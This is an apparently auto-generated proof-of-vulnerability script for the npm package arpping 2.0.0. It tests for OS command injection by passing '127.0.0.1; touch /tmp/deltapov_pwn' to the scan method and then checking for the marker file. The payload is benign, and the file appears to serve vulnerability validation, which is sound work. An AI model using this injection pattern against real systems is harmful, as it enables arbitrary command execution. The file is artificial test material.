// Auto-generated PoV skeleton for arpping_2.0.0 (CWE-78)
// Package: arpping
const fs = require('fs');
const Arpping = require('arpping');

try {
    // instantiate with default options
    const arpping = new Arpping();

    // invoke the scanning method with a payload that attempts command injection
    // the exact method name is `scan`, which accepts a target (IP/range) and a callback
    arpping.scan('127.0.0.1; touch /tmp/deltapov_pwn', (err, results) => {
        // ignore results; the goal is to trigger the injected command
    });
} catch (e) {
    // swallow any errors to keep the script running
}

if (fs.existsSync('/tmp/deltapov_pwn')) {
    console.log("DELTATAINT_TRIGGERED");
} else {
    console.log("no_trigger");
}